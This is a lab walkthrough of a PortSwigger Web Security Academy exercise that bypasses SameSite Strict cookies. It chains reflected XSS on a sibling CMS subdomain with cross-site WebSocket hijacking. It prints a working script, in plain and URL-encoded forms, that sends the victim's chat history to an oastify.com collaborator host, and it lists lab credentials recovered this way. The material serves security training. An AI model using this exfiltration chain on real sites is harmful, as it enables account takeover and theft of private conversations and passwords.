---
title: "SameSite Strict Bypass via Sibling Domain | PortSwigger"
description: >-
  SameSite Strict Bypass via Sibling Domain notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: repeat
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# SameSite Strict Bypass via Sibling Domain

### SameSite Strict Bypass via Sibling Domain

{% embed URL="https://portswigger.net/web-security/CSRF/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-sibling-domain" %}

Lab: Live chat functionality is vulnerable to cross-site WebSocket hijacking (CSWSH). The objective of the lab is to access the victim's account by extracting the chat history to the default Burp Collaborator server; the history contains clear credentials.

Use the exploit server provided to launch a CSWSH attack that exfils the history of the victim's cat.

<figure><img src="../../.gitbook/assets/{7077EE3F-FCC1-4C57-93C4-C3CAB5D62566}.png" alt=""><figcaption></figcaption></figure>

The chat works via WebSocket and the history passes through it.

<figure><img src="../../.gitbook/assets/{99CDB8D3-7BCF-406B-ABC0-957929E902F0}.png" alt=""><figcaption></figcaption></figure>

The session cookie is sent with SameSite (blocking conventional cross-site redirection scenarios).

<figure><img src="../../.gitbook/assets/{AD8D348C-2ADA-41F7-BA49-EBA0E268CDED}.png" alt=""><figcaption></figcaption></figure>

The JavaScript client-side file (e.g. `chat.js`) is loaded from a CMS subdomain that returns a `Access-Control-Allow-Origin` header allowing interaction from this subdomain.

<figure><img src="../../.gitbook/assets/{671EAEB4-A3C4-478E-B363-657987271AE6}.png" alt=""><figcaption></figcaption></figure>

The CMS authentication panel is vulnerable to script injection via the `username` parameter (e.g. `?username=<script>alert(0)</script>&password=test`).

<figure><img src="../../.gitbook/assets/{4A2E88B4-ABF1-4666-B7AA-CCE1BAC2BF4D}.png" alt="" width="375"><figcaption></figcaption></figure>

```javascript
<script>alert(0)</script>
```

<figure><img src="../../.gitbook/assets/{8FAC89E0-C2E4-4E67-989C-72DAC9B97E9F}.png" alt=""><figcaption></figcaption></figure>

```
/login?username=<script>alert(0)</script>&password=test
```

<figure><img src="../../.gitbook/assets/{087408EC-76DA-4130-B9E6-9168FD20BFAE}.png" alt=""><figcaption></figcaption></figure>

Using this injection, you can run JavaScript in the context of the vulnerable sub-domain, thus establishing an authenticated WebSocket (cookies are then sent, since the origin is the same) to the chat server.

### Approach (summary)

1. Place a malicious script in the `username` parameter of the CMS subdomain login form.
2. This script opens a WebSocket connection to the chat server and sends a `READY` signal.

{% code overflow="wrap" %}
```javascript
<script>
  var ws = new WebSocket("https://0a5900a203763a50c2810c7a0074009d.web-security-academy.net/chat");

  ws.onopen = function() {
    ws.send("READY");
  };

  ws.onmessage = function(info) {
    fetch("https://68cxlq1fllh96z60yqiw496jiao4cu0j.oastify.com/?data=" + btoa(info.data));
  };
</script>
```
{% endcode %}

3. Upon receiving messages from the WebSocket (cat history), the `fetch` script encodes these data (base64) to an attacker-controlled server (OAST/Oastify).

```bash
/?data=eyJ1c2VyIjoiQ09OTkVDVEVEIiwiY29udGVudCI6Ii0tIE5vdyBjaGF0dGluZyB3aXRoIEhhbCBQbGluZSAtLSJ9
```

<figure><img src="../../.gitbook/assets/{4239C10B-F14F-4BAD-8DE4-C56725B89462}.png" alt=""><figcaption></figcaption></figure>

Host/serve a redirect on the exploit server to push the victim to visit the vulnerable URL (login with `username` containing the script).

```bash
echo "eyJ1c2VyIjoiQ09OTkVDVEVEIiwiY29udGVudCI6Ii0tIE5vdyBjaGF0dGluZyB3aXRoIEhhbCBQbGluZSAtLSJ9" | base64 -d
```

#### Results Observed

* When the exfilted query was received, the `data` parameter contained a base string64; By decoding it we get the cat's entrance.
* Example of paidload received (base64 decoded):

```json
{"user":"CONNECTED","content":"-- Now chatting with Hal Pline --"}
```

<figure><img src="../../.gitbook/assets/{70D4995F-55D5-4C8F-B32A-7D6EEE4107AF}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{ED87981F-0C21-4DF7-97AD-DCC251F79623}.png" alt=""><figcaption></figcaption></figure>

By injecting from the authenticated context (CMS subdomain), the script transmitted messages containing user conversations and, in this case, a message containing the credentials in plain language.

{% code overflow="wrap" %}
```
https://cms-0a5900a203763a50c2810c7a0074009d.web-security-academy.net/login?username=%3Cscript%3E+++var+ws+%3D+new+WebSocket%28%22https%3A%2F%2F0a5900a203763a50c2810c7a0074009d.web-security-academy.net%2Fchat%22%29%3B++++ws.onopen+%3D+function%28%29+%7B+++++ws.send%28%22READY%22%29%3B+++%7D%3B++++ws.onmessage+%3D+function%28info%29+%7B+++++fetch%28%22https%3A%2F%2F68cxlq1fllh96z60yqiw496jiao4cu0j.oastify.com%2F%3Fdata%3D%22+%2B+btoa%28info.data%29%29%3B+++%7D%3B+%3C%2Fscript%3E&password=ef
```
{% endcode %}

{% code overflow="wrap" %}
```javascript
<script>
  location="https://cms-0a5900a203763a50c2810c7a0074009d.web-security-academy.net/login?username=%3Cscript%3E+++var+ws+%3D+new+WebSocket%28%22https%3A%2F%2F0a5900a203763a50c2810c7a0074009d.web-security-academy.net%2Fchat%22%29%3B++++ws.onopen+%3D+function%28%29+%7B+++++ws.send%28%22READY%22%29%3B+++%7D%3B++++ws.onmessage+%3D+function%28info%29+%7B+++++fetch%28%22https%3A%2F%2F68cxlq1fllh96z60yqiw496jiao4cu0j.oastify.com%2F%3Fdata%3D%22+%2B+btoa%28info.data%29%29%3B+++%7D%3B+%3C%2Fscript%3E&password=ef";
</script>
```
{% endcode %}

#### Extracted Credentials (as Noted)

* `carlos:hdf3fkk8h7tnltupqs5t` (credentials found in cat history)

{% code overflow="wrap" %}
```json
{"user":"Hal Pline","content":"No problem carlos, it's hdf3fkk8h7tnltupqs5t"}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{D71DB3CA-4B55-4DA1-A891-F5EC4C58E23F}.png" alt=""><figcaption></figcaption></figure>
